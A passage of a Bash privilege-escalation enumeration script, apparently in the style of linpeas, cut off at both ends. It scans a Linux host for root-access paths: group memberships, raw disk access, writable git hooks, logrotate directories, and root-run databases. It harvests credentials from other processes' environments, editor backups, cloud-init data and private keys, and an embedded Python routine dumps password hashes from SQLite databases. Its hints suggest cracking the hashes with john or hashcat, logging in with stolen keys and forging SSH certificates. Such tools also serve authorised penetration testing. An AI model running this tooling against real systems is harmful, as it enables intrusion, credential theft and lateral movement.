        SSHD_ODD=$(printf '%s\n' "$SSHD_CONF" | grep -iE '^[[:space:]]*(PermitEmptyPasswords[[:space:]]+yes|AuthorizedKeysCommand|AuthorizedKeysFile[[:space:]]+/|PermitRootLogin[[:space:]]+yes|PermitUserEnvironment[[:space:]]+yes|StrictModes[[:space:]]+no|TrustedUserCAKeys|AuthorizedPrincipals|AllowUsers|AllowGroups|DenyUsers|Match[[:space:]])')
        [ -n "$SSHD_ODD" ] && add_finding INFO "sshd settings worth knowing" \
            "$(printf '%s\n' "$SSHD_ODD" | cap_list 8)" "sshd -T 2>/dev/null | head -40"
    fi
fi

# ==================== GROUPS THAT GRANT ACCESS =====================
# Beyond the well-known ones: any extra group is there for a reason, so
# show what it lets you reach that others cannot.
if [ "$IS_ROOT" -eq 0 ]; then
    MY_PGRP=$(id -gn 2>/dev/null)
    for grp in $MY_GROUPS; do
        case "$grp" in
            "$MY_PGRP"|docker|lxd|lxc|disk|shadow|adm|video|sudo|wheel|users|cdrom|floppy|audio|dip|plugdev|netdev|games|dialout|nogroup) continue ;;
            root)
                add_finding HIGH "Member of group 'root' (gid 0)" \
                    "Every file that is group-root readable or writable is open to you." \
                    "find / -xdev -group root -perm -g+w ! -perm -o+w 2>/dev/null | head -40" ;;
            incus-admin|incus|microk8s|libvirt|libvirtd|kvm)
                add_finding HIGH "Member of group '$grp'" \
                    "Controls containers or virtual machines that run as root on this host." "id" ;;
            lpadmin)
                add_finding MED "Member of group 'lpadmin'" \
                    "Can administer CUPS, whose scheduler runs as root (printer backends, FileDevice, error log path)." \
                    "grep -vE '^#|^$' /etc/cups/cups-files.conf /etc/cups/cupsd.conf 2>/dev/null | head -40" ;;
            systemd-journal)
                add_finding MED "Member of group 'systemd-journal'" "Can read the full system journal." \
                    "journalctl --no-pager 2>/dev/null | grep -iE 'passw|secret|token' | head -20" ;;
        esac
        G_OWN=$(timeout 10 find /etc /opt /srv /usr/local /var /home /mnt /media /root /run /dev -xdev -group "$grp" \
            \( -perm -g+w -o \( -perm -g+r ! -perm -o+r \) \) ! -path '/var/lib/dpkg/*' ! -path '/var/cache/*' \
            -exec ls -ld {} + 2>/dev/null | head -12)
        [ -n "$G_OWN" ] || continue
        case "$grp" in root) continue ;; esac
        add_finding MED "Group '$grp' gives you access that other users do not have" \
            "$(printf '%s\n' "$G_OWN" | cap_list 10)
Written or read through group rights only. Check which of these root or a service uses." \
            "find / -xdev -group $grp 2>/dev/null | head -40"
    done
fi

# ================= DISKS, MOUNTS AND DEVICE NODES ==================
if [ "$IS_ROOT" -eq 0 ]; then
    BLK=$(find /dev -type b \( -readable -o -writable \) -exec ls -l {} + 2>/dev/null | head -12)
    [ -n "$BLK" ] && add_finding CRIT "Block devices you can read or write directly" \
        "$(printf '%s\n' "$BLK" | cap_list 10)
Raw access to a disk bypasses every file permission on the filesystem it holds.
Device behind /: $(awk '$5=="/" {print $(NF-1); exit}' /proc/self/mountinfo 2>/dev/null)" \
        "lsblk 2>/dev/null
df -h /"

    for mdev in /dev/mem /dev/kmem /dev/port; do
        [ -r "$mdev" ] && add_finding HIGH "$mdev is readable" "$(ls -l "$mdev" 2>/dev/null)" "ls -l $mdev"
    done

    DEVNODES=$(timeout 20 find / -xdev \( -type b -o -type c \) -not -path '/dev/*' -not -path '/proc/*' \
        -not -path '/sys/*' -not -path '/snap/*' \( -readable -o -writable \) -exec ls -l {} + 2>/dev/null \
        | grep -vE ' 1, +[35789] | 5, +[02] ' | head -10)
    [ -n "$DEVNODES" ] && add_finding HIGH "Device nodes outside /dev that you can open" \
        "$(printf '%s\n' "$DEVNODES" | cap_list 8)
A device node works wherever it sits. A disk node in a chroot or build directory gives the same
raw access as the one under /dev (compare the major,minor numbers with lsblk)." \
        "lsblk 2>/dev/null
cat /proc/partitions"

    # fstab entries any user may mount, and the options they get
    if [ -r /etc/fstab ]; then
        FSTAB_USER=""
        FSTAB_SEV=MED
        while read -r fsrc fmp ftype fopts _; do
            case "$fsrc" in '#'*|'') continue ;; esac
            case ",$fopts," in
                *,user,*|*,users,*|*,owner,*|*,group,*)
                    case "$fsrc$fmp,$fopts," in *,suid,*|*,dev,*) ;; /dev/sr*|/dev/cdrom*|/dev/fd[0-9]*|/dev/dvd*|*floppy*|*cdrom*) continue ;; esac
                    fnote=""
                    case ",$fopts," in *,suid,*|*,dev,*) fnote="  <- explicit suid/dev: setuid files and device nodes inside are honoured"; FSTAB_SEV=HIGH ;; esac
                    case "$fsrc" in /*)
                        fw=$(why_writable "$fsrc") && { fnote="$fnote  <- source: $fw"; FSTAB_SEV=CRIT; } ;;
                    esac
                    FSTAB_USER="${FSTAB_USER}$fsrc $fmp $ftype $fopts$fnote
" ;;
            esac
            case "$fopts" in *credentials=*)
                cf=$(printf '%s' "$fopts" | grep -oE 'credentials=[^,]+' | cut -d= -f2)
                [ -r "$cf" ] && add_finding HIGH "Readable mount credentials file: $cf" \
                    "fstab: $fsrc $fmp $ftype" "cat $cf" ;;
            esac
            case "$fopts" in *password=*|*pass=*)
                add_finding HIGH "Password in /etc/fstab mount options" "$fsrc $fmp $ftype $fopts" "cat /etc/fstab" ;;
            esac
        done < /etc/fstab
        [ "$FSTAB_SEV" != MED ] && FSTAB_USER=$(printf '%s' "$FSTAB_USER" | grep -F '<-')
        [ -n "$FSTAB_USER" ] && add_finding "$FSTAB_SEV" "Filesystems any user may mount (fstab user/owner option)" \
            "$(printf '%s' "$FSTAB_USER" | cap_list 6)
'user' implies nosuid,nodev unless the entry turns them back on." \
            "grep -vE '^#|^$' /etc/fstab"
    fi

    # logrotate runs as root in directories it is told about
    LR_W=""
    while IFS= read -r lp; do
        [ -n "$lp" ] || continue
        ld=$(dirname "$lp")
        case "$ld" in *'*'*) ld=${ld%%/\**} ;; esac
        [ -d "$ld" ] && [ -w "$ld" ] && LR_W="${LR_W}$lp  (directory $ld is writable by you)
"
    done < <(cat /etc/logrotate.conf /etc/logrotate.d/* 2>/dev/null | grep -vE '^[[:space:]]*#' \
        | awk '/\{/ {n=0; drop=0; gsub(/\{/, ""); for (i=1;i<=NF;i++) if ($i ~ /^"?\//) {gsub(/"/, "", $i); held[++n]=$i}; inb=1; next}
               inb && $1=="su" && $2!="root" {drop=1}
               /\}/ {if (!drop) for (i=1;i<=n;i++) print held[i]; inb=0; n=0}' | sort -u)
    LR_VER=""
    command -v logrotate >/dev/null 2>&1 && LR_VER=$(logrotate --version 2>&1 | head -1)
    [ -n "$LR_W" ] && add_finding HIGH "logrotate (root) rotates logs in a directory you can write" \
        "$(printf '%s' "$LR_W" | cap_list 6)
${LR_VER:+logrotate version: $LR_VER
}Rotation creates, renames and chowns files here as root, which is racy when you own the directory." \
        "logrotate --version 2>&1 | head -1
grep -rn -A8 '$(printf '%s' "$LR_W" | head -1 | awk '{print $1}')' /etc/logrotate.conf /etc/logrotate.d/ 2>/dev/null"
fi

# ==================== MORE PLACES SECRETS END UP ===================
# Password databases under other names
for sf in /etc/shadow- /etc/gshadow /etc/gshadow- /etc/security/opasswd /etc/master.passwd \
    /etc/shadow.bak /etc/shadow.old /etc/shadow~ /var/backups/shadow.bak /var/backups/gshadow.bak /var/backups/passwd.bak; do
    [ "$IS_ROOT" -eq 0 ] && [ -f "$sf" ] && [ -r "$sf" ] && [ -s "$sf" ] || continue
    grep -qE ':\$[0-9a-z]+\$' "$sf" 2>/dev/null || continue
    add_finding HIGH "Readable copy of the password hashes: $sf" "$(ls -l "$sf" 2>/dev/null)" \
        "cat $sf
john --wordlist=/usr/share/wordlists/rockyou.txt $sf"
done

# Environment of processes you may inspect (same uid): services often get
# their secrets this way, and a process that dropped privileges keeps them.
if [ "$IS_ROOT" -eq 0 ]; then
    MY_SID=$(ps -o sid= -p $$ 2>/dev/null | tr -d ' ')
    ENV_HITS=""
    ENV_N=0
    for envf in /proc/[0-9]*/environ; do
        [ -r "$envf" ] || continue
        epid=${envf#/proc/}; epid=${epid%/environ}
        [ "$(ps -o sid= -p "$epid" 2>/dev/null | tr -d ' ')" = "$MY_SID" ] && continue
        eh=$( { tr '\0' '\n' < "$envf"; } 2>/dev/null \
            | grep -E '^[A-Za-z0-9_]*(PASS|PASSWD|PASSWORD|PWD|SECRET|TOKEN|API_?KEY|CREDENTIAL|PRIVATE_KEY)[A-Za-z0-9_]*=.+' \
            | grep -vE '^(PWD|OLDPWD)=' | head -4)
        [ -n "$eh" ] || continue
        ENV_HITS="${ENV_HITS}pid $epid: $( { tr '\0' ' ' < "/proc/$epid/cmdline"; } 2>/dev/null | cut -c1-90)
$(printf '%s\n' "$eh" | cut -c1-140 | sed 's/^/    /')
"
        ENV_N=$((ENV_N + 1)); [ "$ENV_N" -ge 5 ] && break
    done
    [ -n "$ENV_HITS" ] && add_finding HIGH "Secrets in the environment of a running process" \
        "$ENV_HITS$(reuse_hint)" \
        "cat /proc/$(printf '%s' "$ENV_HITS" | head -1 | sed -E 's/^pid ([0-9]+).*/\1/')/environ | tr '\\0' '\\n'"
fi

# Editor leftovers next to protected files: swap files and backups keep the
# content of a file you may not be able to read directly.
LEFTOVERS=$(timeout 15 find /etc /opt /srv /var/www /var/backups /root /usr/local /home -maxdepth 5 -type f -readable \
    \( -name '.*.sw[a-p]' -o -name '*~' -o -name '*.save' -o -name '*.orig' -o -name '#*#' \) -size -2000k \
    ! -user "$ME" ! -path '*/node_modules/*' ! -path '/etc/alternatives/*' 2>/dev/null | head -30)
if [ -n "$LEFTOVERS" ]; then
    LEFT_INFO=""
    while IFS= read -r lf; do
        [ -n "$lf" ] || continue
        lh=$(grep -aiE "$CRED_RE" "$lf" 2>/dev/null | grep -avEi "$NOISE_RE" | head -3 | tr -c '[:print:]\n' '.' | cut -c1-160)
        if [ -n "$lh" ]; then
            add_finding HIGH "Credentials in an editor swap/backup file: $lf" \
                "$(printf '%s\n' "$lh" | sed 's/^/  /')
$(reuse_hint)" "strings $lf | head -60"
        else
            LEFT_INFO="${LEFT_INFO}$lf
"
        fi
    done <<< "$LEFTOVERS"
    [ -n "$LEFT_INFO" ] && add_finding INFO "Readable editor swap/backup files of other users" \
        "$(printf '%s' "$LEFT_INFO" | cap_list 8)" ""
fi

# cloud-init: collected logs and instance data carry the original user-data
while IFS= read -r ct; do
    [ -n "$ct" ] || continue
    cmem=$(timeout 10 tar tzf "$ct" 2>/dev/null | grep -iE 'user-data|instance-data|cloud-config' | head -5)
    chit=$(timeout 10 tar xzOf "$ct" 2>/dev/null | grep -aiE "$CRED_RE|^[[:space:]]*-?[[:space:]]*[a-z0-9_-]+:[^:[:space:]]+$" \
        | grep -aiE 'passw|chpasswd|secret|token' | grep -avEi "$NOISE_RE" | head -4 | cut -c1-160)
    [ -n "$cmem$chit" ] || continue
    add_finding HIGH "Readable cloud-init log bundle with user-data: $ct" \
        "$(ls -l "$ct" 2>/dev/null)
${cmem:+contains: $(printf '%s' "$cmem" | tr '\n' ' ')}
$(printf '%s\n' "$chit" | sed 's/^/  /')
$(reuse_hint)" \
        "tar tzf $ct
tar xzOf $ct | grep -iE 'passw|secret|token'"
done < <(timeout 15 find /var/log /var/tmp /tmp /root /home /srv /opt /var/lib/cloud /var/backups -maxdepth 4 -type f -readable \
    \( -name 'cloud-init*.tar*' -o -name '*cloud-init*logs*' \) 2>/dev/null | head -5)
for cj in /run/cloud-init/instance-data-sensitive.json /var/lib/cloud/instance/user-data.txt.i \
    /var/lib/cloud/instance/vendor-data.txt /var/lib/cloud/seed/nocloud/user-data /var/lib/cloud/seed/nocloud-net/user-data; do
    [ "$IS_ROOT" -eq 0 ] && [ -r "$cj" ] && [ -s "$cj" ] || continue
    add_finding HIGH "Readable cloud-init instance data: $cj" \
        "$(grep -aiE 'passw|secret|token|ssh-|chpasswd' "$cj" 2>/dev/null | head -5 | cut -c1-160 | sed 's/^/  /')" "cat $cj"
done

# Private keys kept outside ~/.ssh
if [ "$IS_ROOT" -eq 0 ]; then
    while IFS= read -r kf; do
        [ -n "$kf" ] || continue
        case "$KEYS_SEEN" in *" $kf "*) continue ;; esac
        kown=$(stat -c '%U' "$kf" 2>/dev/null)
        [ "$kown" = "$ME" ] && continue
        ktype=$(head -c 200 "$kf" 2>/dev/null | grep -aoE '^-----BEGIN [A-Z ]*PRIVATE KEY' | head -1 | sed 's/^-----//')
        [ -n "$ktype" ] || continue
        kenc="no passphrase marker found"
        grep -aq 'ENCRYPTED' "$kf" 2>/dev/null && kenc="passphrase-protected"
        case "$ktype" in *OPENSSH*)
            if sed '1d;$d' "$kf" 2>/dev/null | tr -d '\n' | base64 -d 2>/dev/null | head -c 80 | grep -aq 'none'; then
                kenc="NOT passphrase-protected"
            else kenc="passphrase-protected"; fi ;;
        esac
        kdir=$(dirname "$kf")
        kctx=""
        [ -r "$kdir/config" ] && kctx="
ssh config next to it: $(grep -iE '^[[:space:]]*(Host|HostName|User|IdentityFile)[[:space:]]' "$kdir/config" 2>/dev/null | tr -s ' \t' ' ' | tr '\n' ';' | cut -c1-200)"
        # which account trusts this key
        kacc=""
        kca=""
        if [ -r "$kf.pub" ] && [ -n "$SSHD_CONF" ]; then
            kcablob=$(awk '{print $2}' "$kf.pub" 2>/dev/null | head -1)
            for caf in $(printf '%s\n' "$SSHD_CONF" | awk 'tolower($1)=="trustedusercakeys" {print $2}'); do
                [ -n "$kcablob" ] && grep -qsF -- "$kcablob" "$caf" 2>/dev/null && kca="$caf"
            done
        fi
        if [ -r "$kf.pub" ]; then
            kblob=$(awk '{print $2}' "$kf.pub" 2>/dev/null | head -1)
            [ -n "$kblob" ] && kacc=$(grep -lsF -- "$kblob" /root/.ssh/authorized_keys /home/*/.ssh/authorized_keys \
                /etc/ssh/authorized_keys/* 2>/dev/null | tr '\n' ' ')
        fi
        ksev=HIGH
        case "$ktype" in *OPENSSH*|*RSA*|*DSA*|*EC*) ;; *) ksev=MED ;; esac
        [ -n "$kacc" ] && ksev=CRIT
        if [ -n "$kca" ]; then
            ksev=CRIT
            kctx="$kctx
This is the SSH user certificate authority: sshd trusts certificates signed by it (TrustedUserCAKeys $kca).
Whoever holds this key can issue a login certificate for any account the principals settings allow:
$(printf '%s\n' "$SSHD_CONF" | grep -iE 'AuthorizedPrincipals|PermitRootLogin' | tr '\n' ';')
signing is: ssh-keygen -s <this key> -I id -n <account> <your-public-key>"
        fi
        add_finding "$ksev" "Readable private key outside ~/.ssh: $kf" \
            "$(ls -l "$kf" 2>/dev/null)
type: ${ktype:-unknown}; $kenc${kacc:+
accepted by: $kacc}$kctx
$(reuse_hint | sed 's/^Passwords get reused. //')" \
            "cp $kf /tmp/k && chmod 600 /tmp/k
ssh-keygen -y -f /tmp/k
ssh -i /tmp/k <user>@127.0.0.1"
    done < <(timeout 20 find /opt /srv /var/www /var/backups /var/lib /etc /usr/local /mnt /tmp /var/tmp /home \
        -maxdepth 6 -type f -readable -size -20k ! -path '/etc/ssl/certs/*' ! -path '/var/lib/dpkg/*' \
        ! -path '*/node_modules/*' ! -path '/usr/local/lib/scan/*' ! -path '*/testdata/*' ! -path '*/tests/*' \
        ! -path '*/test/*' ! -path '*/examples/*' ! -path '*/site-packages/*' ! -path '*/dist-packages/*' \
        ! -path '*/doc/*' ! -path '*/docs/*' ! -path '*/src/*' ! -path '*/third_party/*' ! -path '*/vendor/*' \
        ! -name '*.go' ! -name '*.py' ! -name '*.js' ! -name '*.md' ! -name '*.txt' ! -name '*.html' ! -name '*.c' \
        -print0 2>/dev/null \
        | xargs -0 -r grep -lsI -m1 -E '[-]{5}BEGIN [A-Z ]*PRIVATE KEY[-]{5}' 2>/dev/null | head -12)
fi

# ================== ACCOUNT DATABASE ODDITIES ======================
UID0=$(awk -F: '$3==0 && $1!="root" {print $1 "  (home " $6 ", shell " $7 ")"}' /etc/passwd 2>/dev/null)
[ -n "$UID0" ] && [ "$IS_ROOT" -eq 0 ] && add_finding HIGH "Accounts other than root with uid 0" \
    "$UID0
Logging in as any of these is being root. Check for a password hash in /etc/passwd, a weak
or reused password, and keys in its home directory." \
    "grep ':0:' /etc/passwd"
if [ "$IS_ROOT" -eq 0 ]; then
    for gf in /etc/group /etc/gshadow; do
        gw=$(why_writable "$gf") || continue
        add_finding CRIT "$gf can be changed by you" \
            "$gf: $gw
Group membership is read from this file: adding yourself to sudo, disk, docker or shadow
takes effect at the next login (newgrp / su - $ME)." \
            "ls -l $gf
getfacl $gf 2>/dev/null"
    done
fi

# ======================= GIT REPOSITORIES ==========================
# Hooks and several settings in .git/config run commands as whoever runs
# git in the repository. A deploy job running as root makes that root.
if [ "$IS_ROOT" -eq 0 ]; then
    PS_ROOT_ARGS=$(ps -eo user=,args= 2>/dev/null | awk '$1=="root"' | cut -c1-300)
    while IFS= read -r gd; do
        [ -n "$gd" ] && [ ! -O "$gd" ] || continue
        [ -e "$gd/HEAD" ] || continue
        gitw=""
        for gt in "$gd/hooks" "$gd/config"; do
            gr=$(why_writable "$gt") && gitw="${gitw}$gt  ($gr)
"
        done
        [ -n "$gitw" ] || continue
        grepo=${gd%/.git}
        gsev=HIGH; guse=""
        gproc=$(printf '%s\n%s\n' "$PS_ROOT_ARGS" "$L1" | grep -F -- "$grepo" | head -2 | cut -c1-200)
        if [ -n "$gproc" ]; then gsev=CRIT; guse="
used by root: $gproc"; fi
        add_finding "$gsev" "Git repository whose hooks or config you can write: $grepo" \
            "$(printf '%s' "$gitw")$guse
Hooks (pre-/post-merge, post-checkout, post-receive ...) and settings such as core.hooksPath,
core.sshCommand and core.fsmonitor run as the account that runs git here." \
            "ls -la $gd/hooks
cat $gd/config"
    done < <(timeout 15 find /opt /srv /var/www /home /usr/local /var/lib /etc /root /mnt -maxdepth 5 -type d \
        \( -name .git -o -name '*.git' \) ! -path '*/node_modules/*' ! -path '*/.cache/*' 2>/dev/null | head -40)
fi

# ====================== SERVICES RUNNING AS ROOT ===================
# Daemons that should not be root: anything they can be asked to read,
# write or run happens as root.
ROOT_DAEMONS=$(ps -eo user=,comm=,args= 2>/dev/null \
    | awk '$1=="root" && $2 ~ /^(mysqld|mariadbd|redis-server|mongod|postgres|memcached|elasticsearch|couchdb|influxd)$/' \
    | cut -c1-170 | head -8)
if [ -n "$ROOT_DAEMONS" ] && [ "$IS_ROOT" -eq 0 ]; then
    RD_SEV=HIGH
    RD_EXTRA=""
    for pd in /usr/lib/mysql/plugin /usr/lib64/mysql/plugin /usr/lib/x86_64-linux-gnu/mariadb19/plugin; do
        pw=$(why_writable "$pd") && RD_EXTRA="$RD_EXTRA
database plugin directory $pd: $pw"
    done
    add_finding "$RD_SEV" "Database server running as root" \
        "$(printf '%s\n' "$ROOT_DAEMONS" | cap_list 10)$RD_EXTRA
These normally run as their own account. Running as root, anything the server can be asked to
read, write or load (file import/export, plugins, modules, config rewrite) happens as root.
Look for its credentials and for how you can reach it (port, socket)." \
        "ps -eo user,pid,args | grep -E 'mysqld|mariadbd|redis|mongod|postgres|php-fpm|java|node|python' | grep -v grep
grep -rnE '^(user|bind|port|socket|secure_file_priv|plugin_dir|requirepass)' /etc/mysql /etc/redis 2>/dev/null | head -20"
fi

# ======================== CONTAINER CONTEXT ========================
if [ -f /.dockerenv ] || [ -f /run/.containerenv ] || grep -qsE 'docker|lxc|kubepods|containerd|podman' /proc/1/cgroup; then
    CAPEFF=$(awk '/^CapEff/ {print $2}' /proc/self/status 2>/dev/null)
    add_finding INFO "This looks like a container" \
        "markers: $(ls /.dockerenv /run/.containerenv 2>/dev/null | tr '\n' ' ')
your effective capabilities: ${CAPEFF:-?}
host paths mounted in: $(grep -E ' /(host|hostfs|mnt/host|rootfs)[ /]' /proc/mounts 2>/dev/null | awk '{print $2}' | tr '\n' ' ')
Look for mounted runtime sockets, host directories and extra capabilities; those are the ways out." \
        "cat /proc/1/cgroup
grep -E 'Cap(Eff|Bnd)' /proc/self/status
mount | grep -vE 'proc|sysfs|tmpfs|cgroup|devpts|mqueue'"
fi

# ====================== WHERE YOU COULD MOVE NEXT ==================
# Getting root is often two hops: another account first. Always show who
# else can log in, which of them are root-equivalent through a group, and
# what stands between you and them.
if [ "$IS_ROOT" -eq 0 ]; then
    LAT=""
    LAT_SEV=INFO
    while IFS=: read -r lu _ luid _ _ lhome lshell; do
        case "$lshell" in */nologin|*/false|*/sync|*/shutdown|*/halt|"") continue ;; esac
        [ "$lu" = "$ME" ] && continue
        lgr=$(id -Gn "$lu" 2>/dev/null | tr ' ' ',')
        lnote=""
        for g in sudo wheel admin docker lxd lxc incus-admin disk shadow root adm libvirt; do
            case ",$lgr," in *",$g,"*)
                [ "$lu" = root ] && continue
                lnote="$lnote  <- in group $g"
                case "$g" in adm) ;; *) LAT_SEV=MED ;; esac ;;
            esac
        done
        lperm=$(ls -ld "$lhome" 2>/dev/null | awk '{print $1}')
        LAT="${LAT}$lu (uid $luid)  home $lhome [${lperm:-missing}]  shell $lshell  groups: ${lgr:-?}$lnote
"
    done < /etc/passwd
    LAT_SELF=""
    for g in sudo wheel admin; do
        in_my_groups "$g" && LAT_SELF="You ($ME) are in group $g: your own password, once you know it, is root through sudo."
    done
    [ -n "$LAT$LAT_SELF" ] && add_finding "$LAT_SEV" "Accounts with a login shell (where you could move next)" \
        "$(printf '%s' "$LAT" | cap_list 14)${LAT_SELF:+
$LAT_SELF}
An account marked with a group above is root-equivalent or close to it: becoming that user is the
goal. Try every password you find against each of these (su, ssh) and against sudo -l." \
        "grep -vE 'nologin|false' /etc/passwd
getent group sudo wheel admin docker lxd disk shadow adm"

    # sudo rule files you cannot read still tell you who has rules
    SUDOD_HIDDEN=$(for sf in /etc/sudoers.d/*; do
        [ -f "$sf" ] && [ ! -r "$sf" ] || continue
        sn=$(basename "$sf"); case "$sn" in README) continue ;; esac
        printf '%s\n' "$sn"
    done)
    [ -n "$SUDOD_HIDDEN" ] && add_finding INFO "sudo rule files you cannot read (the names say who has rules)" \
        "$(printf '%s\n' "$SUDOD_HIDDEN" | cap_list 10)
A file named after an account or service usually grants that account something." \
        "ls -la /etc/sudoers.d/"
fi

# ============ CUSTOM PROGRAMS AND SERVICES ON THIS BOX =============
# Whatever did not come from a package was put here by someone, and is
# where the mistakes are. List it so it gets read.
if [ "$IS_ROOT" -eq 0 ]; then
    ps_snap
    CUST_PROC=$(printf '%s\n' "$PS_SNAPS" | grep -vE '^[^ ]+ +\[|gtfo-check|ps -eo' | grep -vF -- "$SELF_NAME" \
        | awk -v me="$ME" '$1 != me {
            u = $1; $1 = ""; cmd = $0; sub(/^ +/, "", cmd); n = split(cmd, a, " "); hit = ""
            for (i = 1; i <= n && i <= 6; i++) {
                if (a[i] ~ /^\// && a[i] !~ /^\/(usr\/(bin|sbin|lib|libexec|share)|bin|sbin|lib|lib64|snap|proc|dev|run\/|sys)\// && a[i] !~ /^\/(bin|sbin)$/) { hit = a[i]; break }
            }
            if (hit != "") print u ": " substr(cmd, 1, 150)
        }' | sort -u | head -14)
    CUST_UNITS=""
    for uf in /etc/systemd/system/*.service /etc/systemd/system/*.timer /etc/systemd/system/*.path /etc/systemd/system/*.socket; do
        [ -f "$uf" ] && [ ! -L "$uf" ] && [ -r "$uf" ] || continue
        is_packaged "$uf" && continue
        uu=$(grep -ihE '^[[:space:]]*User[[:space:]]*=' "$uf" 2>/dev/null | tail -1 | cut -d= -f2- | tr -d '[:space:]')
        ue=$(grep -ihE '^[[:space:]]*(ExecStart|OnCalendar|OnUnitActiveSec|OnBootSec|Path[A-Za-z]+|DirectoryNotEmpty|ListenStream)[[:space:]]*=' "$uf" 2>/dev/null | head -2 | tr -s ' \t' ' ' | tr '\n' ';' | cut -c1-150)
        CUST_UNITS="${CUST_UNITS}$(basename "$uf")  runs as ${uu:-root}  $ue
"
    done
    CUST_BIN=""
    for cb in /usr/local/bin/* /usr/local/sbin/*; do
        [ -e "$cb" ] || continue
        is_packaged "$cb" && continue
        CUST_BIN="${CUST_BIN}$(ls -ld "$cb" 2>/dev/null | awk '{printf "%s %s:%s ", $1, $3, $4; for (i = 9; i <= NF; i++) printf "%s ", $i; print ""}')
"
    done
    if [ -n "$CUST_PROC$CUST_UNITS$CUST_BIN" ]; then
        CUST_SEV=INFO
        printf '%s\n%s\n' "$CUST_PROC" "$CUST_UNITS" | grep -qE '^root: |runs as root' && CUST_SEV=MED
        add_finding "$CUST_SEV" "Custom services and programs (not from packages): read these" \
            "${CUST_PROC:+running, started from outside the system directories:
$(printf '%s\n' "$CUST_PROC" | sed 's/^/  /')
}${CUST_UNITS:+systemd units added by hand:
$(printf '%s' "$CUST_UNITS" | head -10 | sed 's/^/  /')
}${CUST_BIN:+in /usr/local/bin and /usr/local/sbin:
$(printf '%s' "$CUST_BIN" | head -14 | sed 's/^/  /')
}A process of root or of another user that runs home-made code is the usual way up: read the
code, its config and the files it touches. Anything in it you can write is listed separately." \
            "ps -eo user,pid,args | grep -vE '\\]\$'
systemctl list-units --type=service --state=running 2>/dev/null | head -40"
    fi
fi

# ===================== WRITABLE DIRECTORIES ========================
if [ "$IS_ROOT" -eq 0 ]; then
    # shellcheck disable=SC2086
    WDIRS=$(timeout 20 find /etc /opt /srv /var/www /usr/local /var/backups /var/lib /var/log /home /mnt $EXTRA_ROOTS \
        -maxdepth 5 -xdev -type d -writable ! -user "$ME" ! -perm -1002 \
        ! -path '/var/lib/php/sessions*' ! -path '/var/lib/dpkg/*' ! -path '/var/lib/apt/*' ! -path '*/node_modules/*' \
        ! -path '/var/lib/snapd/*' ! -path '*/.git/*' ! -path '*/__pycache__*' ! -path '/var/lib/systemd/*' \
        -exec ls -ld {} + 2>/dev/null | head -25)
    if [ -n "$WDIRS" ]; then
        WD_SEV=MED
        printf '%s\n' "$WDIRS" | grep -qE ' /(etc|usr/local/(bin|sbin|lib))(/| *$)' && WD_SEV=HIGH
        add_finding "$WD_SEV" "Directories outside your home that you can write" \
            "$(printf '%s\n' "$WDIRS" | cap_list 14)
Write access to a directory means every file in it can be replaced or added, whatever the
files' own permissions say. It matters when a privileged user or job uses that directory
(a web root served as another user, a job that processes everything in it, a config drop-in)." \
            "find / -xdev -type d -writable ! -user $ME 2>/dev/null | grep -vE '^/(proc|sys|dev|run|tmp|var/tmp)' | head -40"
    fi
fi

# ================== DATABASES AND PASSWORD HASHES ==================
# An application database you can read is its user table: logins and
# hashes of people who also have accounts on this box.
HASH_RE='\$2[aby]\$[0-9]{2}\$[./A-Za-z0-9]{53}|\$[156]\$[./A-Za-z0-9]{1,16}\$[./A-Za-z0-9]{22,86}|\$apr1\$[./A-Za-z0-9]{1,8}\$[./A-Za-z0-9]{22}|\$argon2(id|i|d)\$[^[:space:]"]{20,}|\$y\$[./A-Za-z0-9$]{40,}|pbkdf2[_:$-](sha256|sha1|sha512)[:$][^[:space:]"]{20,}'
hash_kind() {
    case "$1" in
        *'$2a$'*|*'$2b$'*|*'$2y$'*) printf 'bcrypt (hashcat -m 3200)' ;;
        *'$6$'*) printf 'sha512crypt (hashcat -m 1800)' ;;
        *'$5$'*) printf 'sha256crypt (hashcat -m 7400)' ;;
        *'$1$'*) printf 'md5crypt (hashcat -m 500)' ;;
        *'$apr1$'*) printf 'Apache apr1 (hashcat -m 1600)' ;;
        *'$argon2'*) printf 'argon2' ;;
        *'$y$'*) printf 'yescrypt' ;;
        *pbkdf2*) printf 'PBKDF2 (hashcat -m 10000 / 10900)' ;;
    esac
}
SQLITE_PY='
import sqlite3, sys, re
p = sys.argv[1]
try:
    c = sqlite3.connect("file:" + p + "?mode=ro&immutable=1", uri=True, timeout=2)
    tabs = [r[0] for r in c.execute("select name from sqlite_master where type=\"table\"")]
except Exception as e:
    sys.exit(0)
sec = re.compile(r"pass|pwd|hash|secret|token|salt|api_?key|otp|totp|credential", re.I)
who = re.compile(r"user|login|name|email|mail|account", re.I)
out = 0
for t in tabs:
    try:
        cols = [r[1] for r in c.execute("pragma table_info(\"%s\")" % t.replace("\"", ""))]
    except Exception:
        continue
    sc = [x for x in cols if sec.search(x)]
    if not sc:
        continue
    wc = [x for x in cols if who.search(x) and x not in sc][:2]
    sel = wc + sc[:3]
    try:
        rows = c.execute("select %s from \"%s\" limit 6" % (", ".join("\"%s\"" % x for x in sel), t.replace("\"", ""))).fetchall()
    except Exception:
        continue
    if not rows:
        continue
    print("table %s (%s)" % (t, ", ".join(sel)))
    for r in rows:
        print("    " + " | ".join(str(v)[:90] for v in r))
    out += 1
    if out >= 4:
        break
for t in tabs:
    try:
        cols = [r[1] for r in c.execute("pragma table_info(\"%s\")" % t.replace("\"", ""))]
        kc = [x for x in cols if re.fullmatch(r"(name|key|option|setting|variable|config_?name)", x, re.I)]
        vc = [x for x in cols if re.fullmatch(r"(value|val|data|setting_?value)", x, re.I)]
        if not (kc and vc):
            continue
        rows = [r for r in c.execute("select \"%s\", \"%s\" from \"%s\" limit 400" % (kc[0], vc[0], t.replace("\"", ""))).fetchall() if sec.search(str(r[0]))][:6]
    except Exception:
        continue
    if rows:
        print("table %s (%s, %s)" % (t, kc[0], vc[0]))
        for r in rows:
            print("    " + " | ".join(str(v)[:90] for v in r))
'
if [ "$IS_ROOT" -eq 0 ]; then
    DB_N=0
    # shellcheck disable=SC2086
    while IFS= read -r dbf; do
        [ -n "$dbf" ] && [ "$DB_N" -lt 8 ] || continue
        head -c 16 "$dbf" 2>/dev/null | grep -q 'SQLite format 3' || continue
        dbo=""
        if command -v python3 >/dev/null 2>&1; then
            dbo=$(timeout 8 python3 -I -c "$SQLITE_PY" "$dbf" 2>/dev/null | head -30)
        elif command -v sqlite3 >/dev/null 2>&1; then
            dbo=$(timeout 8 sqlite3 -readonly "$dbf" '.tables' 2>/dev/null | tr -s ' \n' ' ' | grep -oiE '[a-z_]*(user|account|login|member|auth|admin|cred)[a-z_]*' | head -6 | sed 's/^/table /')
        else
